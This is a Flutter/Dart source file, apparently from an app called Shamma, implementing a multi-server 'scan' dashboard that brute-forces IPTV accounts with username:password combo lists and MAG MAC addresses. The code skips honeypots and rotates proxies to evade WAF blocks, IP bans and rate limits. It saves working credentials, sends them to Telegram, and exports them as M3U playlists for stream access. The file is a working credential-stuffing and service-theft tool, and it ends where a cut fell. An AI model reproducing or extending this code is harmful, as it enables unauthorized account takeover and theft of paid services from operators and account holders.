// ignore_for_file: avoid_print
import 'dart:io';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'package:audioplayers/audioplayers.dart';
import 'package:executor/executor.dart';
import 'package:wakelock_plus/wakelock_plus.dart';
import 'package:share_plus/share_plus.dart';
import '../services/scanner_service.dart';
import '../services/scan_foreground_service.dart';
import '../services/ai_manager.dart';
import '../services/telegram_notifier.dart';
import '../services/proxy_manager.dart';
import '../services/notification_service.dart';
import '../services/honeypot_service.dart';
import '../services/mac_learning_service.dart';
import 'player_screen.dart';
import '../services/translations.dart';
import '../utils/format_utils.dart';
import '../utils/hits_dir.dart';

// ── État par serveur ─────────────────────────────────────────────────────────
class _SrvStat {
  int tested  = 0;
  int hits    = 0;
  int errors  = 0;
  bool done   = false;
  bool paused = false;
  final Set<String> checkpoint = {};
}

class MultiDashboardScreen extends StatefulWidget {
  final List<String> servers;
  final List<String> combos;
  final int threads;
  final String language;
  final AIManager aiManager;
  final TelegramNotifier telegram;
  final ProxyManager proxyManager;
  final bool useProxies;
  final String scannerName;
  final bool isExtreme;

  const MultiDashboardScreen({
    super.key,
    required this.servers,
    required this.combos,
    required this.threads,
    required this.language,
    required this.aiManager,
    required this.telegram,
    required this.proxyManager,
    required this.useProxies,
    required this.scannerName,
    this.isExtreme = false,
  });

  @override
  State<MultiDashboardScreen> createState() => _MultiDashboardScreenState();
}

class _MultiDashboardScreenState extends State<MultiDashboardScreen>
    with SingleTickerProviderStateMixin {
  String t(String key) => Translations.t(widget.language, key);

  final _scanner = ScannerService();
  final _hitPlayer = AudioPlayer();
  late final TabController _tab;

  bool _isScanning = false;
  bool _dedupHits = false;
  final Map<String, _SrvStat> _stats = {};
  final Map<String, double> _serverScores = {}; // score sonde 0.0–1.0
  final List<Map<String, dynamic>> _allHits = [];
  final List<Map<String, dynamic>> _logs = [];

  DateTime _startTime = DateTime.now();
  int _cpm = 0;
  final List<int> _cpmHistory = [];

  @override
  void initState() {
    super.initState();
    _tab = TabController(length: 2, vsync: this);
    _scanner.extremeMode = widget.isExtreme;
    for (final srv in widget.servers) {
      _stats[srv] = _SrvStat();
    }
    NotificationService.init();
    _startScan();
  }

  @override
  void dispose() {
    _tab.dispose();
    _hitPlayer.dispose();
    super.dispose();
  }

  // ── Totaux ───────────────────────────────────────────────────────────────
  int get _totalTested => _stats.values.fold(0, (a, s) => a + s.tested);
  int get _totalHits   => _stats.values.fold(0, (a, s) => a + s.hits);
  int get _totalWork   => widget.servers.length * widget.combos.length;
  int get _doneServers => _stats.values.where((s) => s.done).length;

  void _pushLog(String combo, String code, String type, String server) {
    _logs.insert(0, {'combo': combo, 'code': code, 'type': type, 'server': server, 'ts': DateTime.now().millisecondsSinceEpoch});
    if (_logs.length > 400) _logs.removeLast();
  }

  // ── Scan ─────────────────────────────────────────────────────────────────
  Future<void> _startScan() async {
    setState(() { _isScanning = true; _startTime = DateTime.now(); });
    try { WakelockPlus.enable(); } catch (_) {}
    ScanForegroundService.start(
      title: 'Multi-scan (${widget.servers.length} serveurs)',
      body: 'Shamma continue en arrière-plan',
    );

    // ① Priorité combos FR/BE — tester les identifiants localisés d'abord
    var orderedCombos = ScannerService.prioritizeCombos(widget.combos);
    orderedCombos = await MacLearningService.prioritizeCombos(orderedCombos);

    // ② Sonde tous les serveurs en parallèle (5 s max chacun), trie du plus réactif au moins
    final probeResults = await Future.wait(
      widget.servers.map((s) => _scanner.probeServer(s).then((score) => MapEntry(s, score))));
    for (final e in probeResults) {
      _serverScores[e.key] = e.value;
    }
    final orderedServers = [...widget.servers]
      ..sort((a, b) => (_serverScores[b] ?? 0).compareTo(_serverScores[a] ?? 0));
    if (mounted) setState(() {});

    // ③ PRE-FLIGHT HONEYPOT CHECK en parallèle sur tous les serveurs
    // Les serveurs détectés honeypot sont écartés du scan (base persistante partagée).
    final honeypotsDetected = <String>[];
    await Future.wait(orderedServers.map((srv) async {
      try {
        final v = await HoneypotService.preflightCheck(srv)
            .timeout(const Duration(seconds: 15), onTimeout: () =>
                HoneypotVerdict(isHoneypot: false, confidence: 0,
                    reason: 'Timeout pre-flight', testedMacs: 0, fakePasses: 0,
                    tokensMatched: false, sampleTokens: []));
        if (v.isHoneypot) honeypotsDetected.add(srv);
      } catch (_) {}
    }));
    if (honeypotsDetected.isNotEmpty) {
      orderedServers.removeWhere(honeypotsDetected.contains);
      for (final hp in honeypotsDetected) {
        _pushLog('--', 'HONEYPOT', 'honeypot', hp);
      }
      if (mounted) setState(() {});
    }
    if (orderedServers.isEmpty) {
      setState(() => _isScanning = false);
      try { WakelockPlus.disable(); } catch (_) {}
      ScanForegroundService.stop();
      if (mounted) ScaffoldMessenger.of(context).showSnackBar(
        const SnackBar(content: Text('Tous les serveurs sont des honeypots — scan annulé'),
                       backgroundColor: Colors.redAccent));
      return;
    }

    NotificationService.updateScanProgress(tested: 0, total: _totalWork, hits: 0, cpm: 0);

    ScannerService.resetAutoThrottle();
    final executor = Executor(concurrency: widget.threads);

    final timer = Stream.periodic(const Duration(seconds: 1)).listen((_) {
      if (!mounted || !_isScanning) return;
      final elapsed = DateTime.now().difference(_startTime).inSeconds;
      if (elapsed > 0) {
        final cpm = ((_totalTested / elapsed) * 60).round();
        setState(() {
          _cpm = cpm;
          _cpmHistory.add(cpm);
          if (_cpmHistory.length > 60) _cpmHistory.removeAt(0);
        });
      }
    });

    for (final server in orderedServers) {
      final stat = _stats[server]!;
      // Charger le checkpoint de reprise pour ce serveur
      final alreadyTested = await _loadCheckpoint(server);
      stat.checkpoint.addAll(alreadyTested);
      if (alreadyTested.isNotEmpty) {
        if (mounted) setState(() => stat.tested = alreadyTested.length);
      }

      int _idx = 0;
      for (final combo in orderedCombos) {
        if (!_isScanning) break;
        if (_idx > 0 && _idx % 50 == 0) await Future.delayed(Duration.zero);
        _idx++;
        executor.scheduleTask(() async {
          if (!_isScanning) return;
          // Pause per-server
          while (stat.paused && _isScanning) {
            await Future.delayed(const Duration(milliseconds: 300));
          }
          if (!_isScanning) return;
          // Skip si déjà testé (reprise)
          final normCombo = combo.trim().toLowerCase();
          if (stat.checkpoint.contains(normCombo)) return;

          // Auto-throttle anti-512 : ralentit si un serveur sature (sans hit).
          final throttleMs = ScannerService.autoThrottleDelayMs;
          if (throttleMs > 0) {
            await Future.delayed(Duration(milliseconds: throttleMs));
            if (!mounted || !_isScanning) return;
          }

          // Délai inter-MAC configurable + cap thermique anti-surchauffe.
          if (ScannerService.interMacDelayMs > 0) {
            await Future.delayed(Duration(milliseconds: ScannerService.interMacDelayMs));
            if (!mounted || !_isScanning) return;
          }
          if (ScannerService.thermalCooldownMs > 0) {
            await Future.delayed(Duration(milliseconds: ScannerService.thermalCooldownMs));
            if (!mounted || !_isScanning) return;
          }

          // Quand les proxys sont actifs, attendre qu'un proxy soit disponible
          // plutôt que de retomber en connexion directe (IP exposée).
          Map<String, String>? proxyMap;
          if (widget.useProxies) {
            proxyMap = widget.proxyManager.getProxy();
            if (proxyMap == null) {
              while (proxyMap == null && mounted && _isScanning) {
                await Future.delayed(const Duration(seconds: 3));
                proxyMap = widget.proxyManager.getProxy();
              }
              if (!mounted || !_isScanning) return;
            }
          }
          try {
            var res = await _scanner.checkAccount(server, combo, 'auto', proxyMap);

            // Retry sur T/O avec un proxy frais
            if (res['reason'] == 'timeout_global' && ScannerService.macRetryCount > 1) {
              Map<String, String>? retryProxy = widget.useProxies ? widget.proxyManager.getProxy() : proxyMap;
              if (widget.useProxies && retryProxy == null) retryProxy = proxyMap;
              try {
                res = await _scanner.checkAccount(server, combo, 'auto', retryProxy);
              } catch (_) {}
            }

            // Succès proxy SEULEMENT si pas de blocage WAF/ban d'IP (sinon on
            // récompense un proxy grillé par Cloudflare et on le réutilise en
            // boucle). Le WAF/BAN_IP est pénalisé plus bas via reportFailure.
            if (widget.useProxies && proxyMap != null) {
              final _rc = (res['responseCode'] ?? '').toString();
              final _px = proxyMap['http'] ?? '';
              if (_rc == 'WAF' || _rc == 'BAN_IP') {
                // pénalisé plus bas via reportFailure
              } else if (_rc.startsWith('429') || _rc.startsWith('503') || _rc.startsWith('430') ||
                         _rc.startsWith('403') || _rc.startsWith('502') || _rc.startsWith('520')) {
                // rate-limit (dont 430) → cooldown plus bas, PAS de récompense
              } else if (_rc.startsWith('CF-')) {
                // erreur CF origine/DNS = serveur mort, pas la faute du proxy → neutre
              } else if (res['valid'] == true || _rc.startsWith('200')) {
                // vrai 200 / HIT = proxy productif → gros bonus (remonte en tête)
                widget.proxyManager.reportSuccess(_px, weight: 3);
              } else {
                // a répondu (404/challenge...) → petit bonus
                widget.proxyManager.reportSuccess(_px, weight: 1);
              }
            }

            stat.checkpoint.add(normCombo);
            _saveCheckpoint(server, normCombo);
            // Auto-throttle : hit jamais compté comme flood ; 512 non productif seulement.
            final _isHit = res['valid'] == true;
            ScannerService.recordThrottleSignal(
                !_isHit && (res['responseCode'] ?? '').toString().startsWith('512'),
                isHit: _isHit);
            if (mounted) setState(() {
              stat.tested++;
              final code = res['responseCode']?.toString() ?? '?';
              if (widget.useProxies && proxyMap != null) {
                if (code == 'BAN_IP' || code == 'WAF') {
                  // IP du proxy grillée (Cloudflare/firewall) → échec, pour la
                  // blacklister après quelques strikes et passer à un proxy frais.
                  widget.proxyManager.reportFailure(proxyMap['http'] ?? '');
                } else if (code.startsWith('429') || code.startsWith('503') ||
                           code.startsWith('403') || code.startsWith('502') ||
                           code.startsWith('520') || code.startsWith('430')) {
                  // Transitoire (rate-limit, dont 430 throttle/anti-bot) → cooldown.
                  widget.proxyManager.reportRateLimit(proxyMap['http'] ?? '');
                }
              }
              if (res['valid'] == true) {
                // Apprentissage MAC : mémoriser le préfixe pour les prochains scans
                final macHit = (res['mac'] ?? '').toString();
                if (res['type'] == 'mag' && macHit.isNotEmpty) {
                  MacLearningService.recordHit(server, macHit);
                }
                stat.hits++;
                final enriched = Map<String, dynamic>.from(res)..['_server'] = server;
                // Dedup : ne pas ajouter si identifiants déjà présents
                final key = res['type'] == 'mag'
                    ? (res['mac'] ?? '').toString()
                    : '${res['user'] ?? ''}:${res['pass'] ?? ''}';
                final alreadyExists = _allHits.any((h) {
                  final hKey = h['type'] == 'mag'
                      ? (h['mac'] ?? '').toString()
                      : '${h['user'] ?? ''}:${h['pass'] ?? ''}';
                  return hKey == key && hKey.isNotEmpty;
                });
                if (!alreadyExists) {
                  _allHits.add(enriched);
                  _saveHit(enriched);
                }
                _pushLog(combo, code, 'hit', server);
                widget.telegram.notifyHit(enriched);
                _hitPlayer.play(AssetSource('hit.wav')).catchError((_) {});
                if (Platform.isAndroid) HapticFeedback.heavyImpact();
                NotificationService.notifyHit(
                  credential: combo,
                  server: server,
                  type: res['type'] ?? 'xtream',
                  expire: res['exp']?.toString() ?? '?',
                );
              } else {
                _pushLog(combo, code, 'invalid', server);
              }
              if (_totalTested % 50 == 0) {
                NotificationService.updateScanProgress(
                  tested: _totalTested, total: _totalWork, hits: _totalHits, cpm: _cpm);
              }
            });
          } catch (_) {
            if (widget.useProxies && proxyMap != null) {
              widget.proxyManager.reportFailure(proxyMap['http'] ?? '');
              // Retry avec un proxy frais
              final retryProxy = widget.proxyManager.getProxy();
              if (retryProxy != null) {
                try {
                  final res2 = await _scanner.checkAccount(server, combo, 'auto', retryProxy);
                  stat.checkpoint.add(normCombo);
                  _saveCheckpoint(server, normCombo);
                  if (mounted) setState(() {
                    stat.tested++;
                    if (res2['valid'] == true) {
                      stat.hits++;
                      final enriched = Map<String, dynamic>.from(res2)..['_server'] = server;
                      _allHits.add(enriched); _saveHit(enriched);
                      _pushLog(combo, res2['responseCode'] ?? '?', 'hit', server);
                      widget.telegram.notifyHit(enriched);
                      _hitPlayer.play(AssetSource('hit.wav')).catchError((_) {});
                    } else {
                      _pushLog(combo, res2['responseCode'] ?? '?', 'invalid', server);
                    }
                  });
                  return;
                } catch (_) {}
              }
            }
            if (mounted) setState(() { stat.tested++; stat.errors++; });
          }
        });
      }
      // Marquer done après toutes les tâches de ce serveur + effacer checkpoint
      executor.scheduleTask(() async {
        if (mounted) setState(() => stat.done = true);
        await _clearCheckpoint(server);
      });
    }

    await executor.join(withWaiting: true);
    timer.cancel();
    try { WakelockPlus.disable(); } catch (_) {}
    ScanForegroundService.stop();
    if (mounted) setState(() => _isScanning = false);
    NotificationService.notifyScanDone(hits: _totalHits, tested: _totalTested, server: '${widget.servers.length} serveurs');
  }

  String _checkpointKey(String server) =>
      'multiscan_ckpt_${server.replaceAll(RegExp(r'[^a-zA-Z0-9]'), '_')}';

  Future<void> _saveCheckpoint(String server, String combo) async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final key = _checkpointKey(server);
      final existing = prefs.getStringList(key) ?? [];
      existing.add(combo);
      if (existing.length > 50000) existing.removeAt(0);
      await prefs.setStringList(key, existing);
    } catch (_) {}
  }

  Future<Set<String>> _loadCheckpoint(String server) async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final key = _checkpointKey(server);
      final saved = prefs.getStringList(key);
      return saved?.toSet() ?? {};
    } catch (_) {
      return {};
    }
  }

  Future<void> _clearCheckpoint(String server) async {
    try {
      final prefs = await SharedPreferences.getInstance();
      await prefs.remove(_checkpointKey(server));
    } catch (_) {}
  }

  Future<void> _saveHit(Map<String, dynamic> hit) async {
    try {
      final base = await getHitsBaseDir();
      final dir = Directory(base);
      if (!await dir.exists()) await dir.create(recursive: true);
      final file = File('${dir.path}/MultiScan_Hits.txt');
      final now = DateTime.now();
      final ts = '${now.day}/${now.month}/${now.year} ${now.hour}:${now.minute}';
      final server = hit['_server'] ?? hit['host'] ?? '?';
      final cred = hit['type'] == 'mag'
          ? 'MAC: ${hit['mac']}'
          : 'USER: ${hit['user']}  PASS: ${hit['pass']}';
      await file.writeAsString(
        '[$ts] $server\n$cred\nExpire: ${hit['exp']}\n\n',
        mode: FileMode.append,
      );
    } catch (_) {}
  }

  Future<void> _shareHits() async {
    if (_allHits.isEmpty) return;
    final buf = StringBuffer('=== MULTI-SCAN HITS (${_allHits.length}) ===\n\n');
    for (final h in _allHits) {
      final srv = h['_server'] ?? h['host'] ?? '?';
      final cred = h['type'] == 'mag'
          ? 'MAC: ${h['mac']}'
          : '${h['user']}:${h['pass']}';
      buf.writeln('$srv  →  $cred  [${h['exp'] ?? '?'}]');
    }
    await Share.share(buf.toString(), subject: 'Multi-Scan Hits');
  }

  Future<void> _exportGroupedM3u() async {
    if (_allHits.isEmpty) return;
    final buf = StringBuffer('#EXTM3U\n');
    // Regrouper par serveur
    final byServer = <String, List<Map<String, dynamic>>>{};
    for (final h in _allHits) {
      final srv = h['_server']?.toString() ?? h['host']?.toString() ?? 'unknown';
      byServer.putIfAbsent(srv, () => []).add(h);
    }
    for (final entry in byServer.entries) {
      final domain = Uri.tryParse(entry.key)?.host ?? entry.key;
      for (final h in entry.value) {
        final m3u = h['m3u']?.toString() ?? '';
        final user = h['user']?.toString() ?? '';
        final pass = h['pass']?.toString() ?? '';
        final live = h['live']?.toString() ?? '0';
        if (m3u.isNotEmpty) {
          buf.writeln('#EXTINF:-1 group-title="$domain" tvg-name="$user",HIT $domain');
          buf.writeln(m3u);
        } else if (user.isNotEmpty && pass.isNotEmpty) {
          final host = h['host']?.toString() ?? entry.key;
          final url = '${host.startsWith('http') ? host : 'http://$host'}/get.php?username=$user&password=$pass&type=m3u_plus&output=ts';
          buf.writeln('#EXTINF:-1 group-title="$domain" tvg-name="$user",HIT $domain (📺$live)');
          buf.writeln(url);
        }
      }
    }
    try {
      final base = await getHitsBaseDir();
      final dir = Directory(base);
      if (!dir.existsSync()) dir.createSync(recursive: true);
      final file = File('${dir.path}/MultiScan_${DateTime.now().millisecondsSinceEpoch}.m3u');
      await file.writeAsString(buf.toString());
      await Share.shareXFiles([XFile(file.path)], subject: 'Multi-Scan M3U Groupé — ${_allHits.length} hits');
    } catch (e) {
      if (mounted) ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text(t('md_export_error').replaceAll('%e', '$e')), backgroundColor: Colors.red[800]));
    }
  }

  String _fmtDuration(Duration d) => fmtDuration(d);

  // ── UI ────────────────────────────────────────────────────────────────────
  @override
  Widget build(BuildContext context) {
    final total = _totalWork;
    final tested = _totalTested;
    final progress = total == 0 ? 0.0 : tested / total;
    final elapsed = DateTime.now().difference(_startTime);
    final avgCpm = _cpmHistory.isEmpty ? _cpm : (_cpmHistory.reduce((a, b) => a + b) / _cpmHistory.length).round();
    final remaining = (total - tested).clamp(0, total);
    final eta = avgCpm > 0 ? _fmtDuration(Duration(minutes: (remaining / avgCpm).ceil())) : '--:--:--';

    return PopScope(
      canPop: !_isScanning,
      onPopInvokedWithResult: (didPop, _) async {
        if (didPop) return;
        final leave = await _confirmStop();
        if (leave && mounted) Navigator.pop(context);
      },
      child: Scaffold(
        backgroundColor: Colors.black,
        appBar: AppBar(
          backgroundColor: const Color(0xFF0D1A2A),
          title: Row(children: [
            Icon(Icons.blur_on, color: Theme.of(context).colorScheme.primary, size: 18),
            SizedBox(width: 6),
            Text('Multi-Scan', style: TextStyle(color: Theme.of(context).colorScheme.primary, fontWeight: FontWeight.bold)),
            const SizedBox(width: 10),
            if (_isScanning)
              SizedBox(width: 10, height: 10, child: CircularProgressIndicator(strokeWidth: 1.5, color: Theme.of(context).colorScheme.primary)),
          ]),
          actions: [
            if (_allHits.isNotEmpty) ...[
              IconButton(icon: const Icon(Icons.playlist_add_check), color: Colors.purpleAccent, onPressed: _exportGroupedM3u, tooltip: t('md_export_m3u')),
              IconButton(icon: const Icon(Icons.share), onPressed: _shareHits, tooltip: t('md_share_hits')),
            ],
            if (_isScanning)
              IconButton(
                icon: const Icon(Icons.stop_circle, color: Colors.redAccent),
                onPressed: () => setState(() => _isScanning = false),
                tooltip: t('md_stop'),
              ),
          ],
          bottom: TabBar(
            controller: _tab,
            tabs: [
              Tab(text: 'Serveurs (${widget.servers.length})'),
              Tab(text: 'Hits (${_allHits.length})'),
            ],
          ),
        ),
        body: LayoutBuilder(builder: (ctx, c) {
          final inner = Column(children: [
          // ── Barre stats globale ──────────────────────────────────────────
          Container(
            color: const Color(0xFF0A1520),
            padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 8),
            child: Column(children: [
              Row(children: [
                _statBox('TESTED', '$tested / $total', Theme.of(context).colorScheme.primary),
                _statBox('HITS', '$_totalHits', Colors.greenAccent),
                _statBox('CPM', '$_cpm', Colors.orange),
                _statBox('ETA', eta, Colors.white70),
                _statBox('DONE', '$_doneServers/${widget.servers.length}', Colors.blueAccent),
              ]),
              const SizedBox(height: 6),
              Stack(alignment: Alignment.center, children: [
                ClipRRect(
                  borderRadius: BorderRadius.circular(6),
                  child: LinearProgressIndicator(value: progress, minHeight: 14,
                      backgroundColor: Colors.grey[900], color: Theme.of(context).colorScheme.primary),
                ),
                Text('${(progress * 100).round()}%  •  ${_fmtDuration(elapsed)}',
                    style: const TextStyle(color: Colors.white, fontSize: 10, fontWeight: FontWeight.bold)),
              ]),
              if (widget.isExtreme)
                Padding(
                  padding: const EdgeInsets.only(top: 4),
                  child: Row(mainAxisAlignment: MainAxisAlignment.center, children: [
                    const Icon(Icons.bolt, size: 12, color: Colors.yellowAccent),
                    const SizedBox(width: 4),
                    Text(t('md_extreme_banner'),
                        style: const TextStyle(color: Colors.yellowAccent, fontSize: 10, letterSpacing: 0.8)),
                  ]),
                ),
              if (widget.useProxies)
                Padding(
                  padding: const EdgeInsets.only(top: 4),
                  child: Builder(builder: (_) {
                    final pm = widget.proxyManager;
                    final parts = <String>[
                      '✅ ${pm.activeCount} ${t('md_proxies_active')}',
                      if (pm.deadCount > 0) '💀 ${pm.deadCount} ${t('md_proxies_dead')}',
                      if (pm.blacklistedCount > 0) '🚫 ${pm.blacklistedCount} ${t('md_proxies_banned')}',
                    ];
                    return Row(mainAxisAlignment: MainAxisAlignment.center, children: [
                      const Icon(Icons.vpn_lock, size: 11, color: Colors.blueAccent),
                      const SizedBox(width: 4),
                      Text(parts.join('  •  '),
                          style: const TextStyle(color: Colors.blueAccent, fontSize: 10)),
                    ]);
                  }),
                ),
            ]),
          ),

          // ── Onglets ──────────────────────────────────────────────────────
          Expanded(
            child: TabBarView(
              controller: _tab,
              children: [
                _buildServersTab(),
                _buildHitsTab(),
              ],
            ),
          ),
          ]);
          if (c.maxWidth < 600) return inner;
          return Align(alignment: Alignment.topCenter, child: ConstrainedBox(
            constraints: BoxConstraints(maxWidth: 720, minHeight: c.maxHeight, maxHeight: c.maxHeight),
            child: inner));
        }),
      ),
    );
  }

  // ── Onglet Serveurs ───────────────────────────────────────────────────────
  Widget _buildServersTab() {
    return ListView.builder(
      padding: const EdgeInsets.all(8),
      itemCount: widget.servers.length,
      itemBuilder: (_, i) {
        final srv = widget.servers[i];
        final stat = _stats[srv]!;
        final total = widget.combos.length;
        final prog = total == 0 ? 0.0 : stat.tested / total;
        final domain = Uri.tryParse(srv)?.host ?? srv;
        final hitColor = stat.hits > 0 ? Colors.greenAccent : Colors.white54;

        return Container(
          margin: const EdgeInsets.only(bottom: 6),
          padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 8),
          decoration: BoxDecoration(
            color: stat.hits > 0 ? const Color(0xFF0A2010) : const Color(0xFF0D1826),
            borderRadius: BorderRadius.circular(8),
            border: Border.all(
              color: stat.hits > 0 ? Colors.greenAccent.withValues(alpha: 0.4)
                  : stat.done ? Colors.white12 : Theme.of(context).colorScheme.primary.withValues(alpha: 0.2),
              width: 0.7,
            ),
          ),
          child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
            Row(children: [
              // État visuel
              Container(
                width: 8, height: 8,
                decoration: BoxDecoration(
                  shape: BoxShape.circle,
                  color: stat.done ? Colors.grey
                      : stat.tested > 0 ? Theme.of(context).colorScheme.primary
                      : Colors.white24,
                ),
              ),
              const SizedBox(width: 8),
              // Badge score sonde
              if (_serverScores.containsKey(srv)) ...[
                Builder(builder: (_) {
                  final sc = _serverScores[srv]!;
                  final col = sc >= 1.0 ? Colors.greenAccent : sc >= 0.5 ? Colors.orangeAccent : Colors.redAccent;
                  final lbl = sc >= 1.0 ? '●' : sc >= 0.5 ? '◑' : '○';
                  return Padding(
                    padding: const EdgeInsets.only(right: 6),
                    child: Text(lbl, style: TextStyle(color: col, fontSize: 10)),
                  );
                }),
              ],
              Expanded(
                child: Text(domain,
                    style: const TextStyle(color: Colors.white, fontWeight: FontWeight.bold, fontSize: 12),
                    overflow: TextOverflow.ellipsis),
              ),
              // Hits
              Container(
                padding: const EdgeInsets.symmetric(horizontal: 7, vertical: 2),
                decoration: BoxDecoration(
                  color: hitColor.withValues(alpha: 0.1),
                  border: Border.all(color: hitColor.withValues(alpha: 0.5), width: 0.6),
                  borderRadius: BorderRadius.circular(10),
                ),
                child: Text('✓ ${stat.hits}', style: TextStyle(color: hitColor, fontSize: 10, fontWeight: FontWeight.bold)),
              ),
              // Bouton Pause/Resume par serveur
              if (_isScanning && !stat.done) ...[
                const SizedBox(width: 6),
                GestureDetector(
                  onTap: () => setState(() => stat.paused = !stat.paused),
                  child: Container(
                    padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 3),
                    decoration: BoxDecoration(
                      color: stat.paused ? Colors.orange.withValues(alpha: 0.2) : Colors.white.withValues(alpha: 0.05),
                      borderRadius: BorderRadius.circular(5),
                      border: Border.all(color: stat.paused ? Colors.orangeAccent : Colors.white24, width: 0.6),
                    ),
                    child: Icon(stat.paused ? Icons.play_arrow : Icons.pause,
                        color: stat.paused ? Colors.orangeAccent : Colors.white38, size: 12),
                  ),
                ),
              ],
              // Bouton LIRE si hits
              if (stat.hits > 0) ...[
                const SizedBox(width: 6),
                GestureDetector(
                  onTap: () {
                    final firstHit = _allHits.firstWhere((h) => h['_server'] == srv, orElse: () => {});
                    if (firstHit.isNotEmpty) {
                      Navigator.push(context, MaterialPageRoute(builder: (_) => PlayerScreen(hit: firstHit, language: widget.language)));
                    }
                  },
                  child: Container(
                    padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 4),
                    decoration: BoxDecoration(
                      gradient: const LinearGradient(colors: [Color(0xFF005C2E), Color(0xFF00A854)]),
                      borderRadius: BorderRadius.circular(5),
                    ),
                    child: Row(mainAxisSize: MainAxisSize.min, children: [
                      const Icon(Icons.play_arrow_rounded, color: Colors.white, size: 14),
                      const SizedBox(width: 2),
                      Text(t('md_play'), style: const TextStyle(color: Colors.white, fontSize: 9, fontWeight: FontWeight.bold)),
                    ]),
                  ),
                ),
              ],
            ]),
            const SizedBox(height: 6),
            // Barre de progression
            ClipRRect(
              borderRadius: BorderRadius.circular(3),
              child: LinearProgressIndicator(
                value: prog,
                minHeight: 4,
                backgroundColor: Colors.grey[900],
                color: stat.hits > 0 ? Colors.greenAccent : Theme.of(context).colorScheme.primary,
              ),
            ),
            const SizedBox(height: 3),
            Row(children: [
              Text('${stat.tested}/$total', style: const TextStyle(color: Colors.white38, fontSize: 9, fontFamily: 'monospace')),
              const Spacer(),
              if (stat.errors > 0)
                Text('${stat.errors} err', style: const TextStyle(color: Colors.amber, fontSize: 9)),
              const SizedBox(width: 6),
              Text(stat.done ? 'FINI' : '${(prog * 100).round()}%',
                  style: TextStyle(color: stat.done ? Colors.white38 : Theme.of(context).colorScheme.primary, fontSize: 9, fontWeight: FontWeight.bold)),
            ]),
          ]),
        );
      },
    );
  }

  List<Map<String, dynamic>> get _displayHits {
    if (!_dedupHits) return _allHits;
    final seen = <String>{};
    return _allHits.where((h) {
      final key = h['type'] == 'mag'
          ? (h['mac'] ?? '').toString()
          : '${h['user'] ?? ''}:${h['pass'] ?? ''}';
      return seen.add(key);
    }).toList();
  }

  // ── Onglet Hits ───────────────────────────────────────────────────────────
  Widget _buildHitsTab() {
    final hits = _displayHits;
    if (_allHits.isEmpty) {
      return Center(child: Column(mainAxisSize: MainAxisSize.min, children: [
        const Icon(Icons.search, size: 48, color: Colors.white12),
        const SizedBox(height: 12),
        Text(t('md_no_hits'), style: const TextStyle(color: Colors.white38)),
        const SizedBox(height: 4),
        Text(t('md_scanning').replaceAll('%n', '${widget.servers.length}'), style: const TextStyle(color: Colors.white24, fontSize: 11)),
      ]));
    }
    return Column(children: [
      Padding(
        padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 4),
        child: Row(children: [
          Text(t('md_hits_count').replaceAll('%n', '${hits.length}'), style: const TextStyle(color: Colors.greenAccent, fontSize: 11, fontWeight: FontWeight.bold)),
          const Spacer(),
          GestureDetector(
            onTap: () => setState(() => _dedupHits = !_dedupHits),
            child: Container(
              padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 3),
              decoration: BoxDecoration(
                color: _dedupHits ? Colors.green.withValues(alpha: 0.15) : Colors.transparent,
                borderRadius: BorderRadius.circular(6),
                border: Border.all(color: _dedupHits ? Colors.greenAccent : Colors.white24, width: 0.6),
              ),
              child: Text(t('md_dedup'), style: TextStyle(fontSize: 10, color: _dedupHits ? Colors.greenAccent : Colors.white38)),
            ),
          ),
        ]),
      ),
      Expanded(child: ListView.builder(
      padding: const EdgeInsets.symmetric(horizontal: 8),
      itemCount: hits.length,
      itemBuilder: (_, i) {
        final hit = hits[hits.length - 1 - i]; // plus récent en tête
        final srv = hit['_server']?.toString() ?? hit['host'] ?? '?';
        final domain = Uri.tryParse(srv)?.host ?? srv;
        final isMag = hit['type'] == 'mag';
        final cred = isMag ? '${hit['mac']}' : '${hit['user']} : ${hit['pass']}';
        final hitType = isMag ? 'MAG' : (hit['hit_type']?.toString() ?? 'XTREAM');

        return Container(
          margin: const EdgeInsets.only(bottom: 6),
          padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 8),
          decoration: BoxDecoration(
            color: const Color(0xFF0A2010),
            borderRadius: BorderRadius.circular(8),
            border: Border.all(color: Colors.greenAccent.withValues(alpha: 0.35), width: 0.7),
          ),
          child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
            Row(children: [
              Container(
                padding: const EdgeInsets.symmetric(horizontal: 5, vertical: 1),
                decoration: BoxDecoration(color: isMag ? Colors.blue : Colors.deepPurple, borderRadius: BorderRadius.circular(3)),
                child: Text(hitType, style: const TextStyle(color: Colors.white, fontSize: 9, fontWeight: FontWeight.bold)),
              ),
              const SizedBox(width: 6),
              Container(
                padding: EdgeInsets.symmetric(horizontal: 5, vertical: 1),
                decoration: BoxDecoration(color: Theme.of(context).colorScheme.primary.withValues(alpha: 0.1), borderRadius: BorderRadius.circular(3)),
                child: Text(domain, style: TextStyle(color: Theme.of(context).colorScheme.primary, fontSize: 9)),
              ),
              const Spacer(),
              GestureDetector(
                onTap: () {
                  Clipboard.setData(ClipboardData(text: isMag ? '${hit['mac']}' : '${hit['user']}:${hit['pass']}'));
                  ScaffoldMessenger.of(context).showSnackBar(
                    SnackBar(content: Text(t('ts_copied')), duration: const Duration(seconds: 1), backgroundColor: Colors.green),
                  );
                },
                child: const Icon(Icons.copy, size: 14, color: Colors.white38),
              ),
              const SizedBox(width: 8),
              GestureDetector(
                onTap: () => Navigator.push(context, MaterialPageRoute(builder: (_) => PlayerScreen(hit: hit, language: widget.language))),
                child: Container(
                  padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 4),
                  decoration: BoxDecoration(
                    gradient: const LinearGradient(colors: [Color(0xFF005C2E), Color(0xFF00A854)]),
                    borderRadius: BorderRadius.circular(5),
                  ),
                  child: Row(mainAxisSize: MainAxisSize.min, children: [
                    const Icon(Icons.play_arrow_rounded, color: Colors.white, size: 14),
                    const SizedBox(width: 2),
                    Text(t('md_play'), style: const TextStyle(color: Colors.white, fontSize: 9, fontWeight: FontWeight.bold)),
                  ]),
                ),
              ),
            ]),
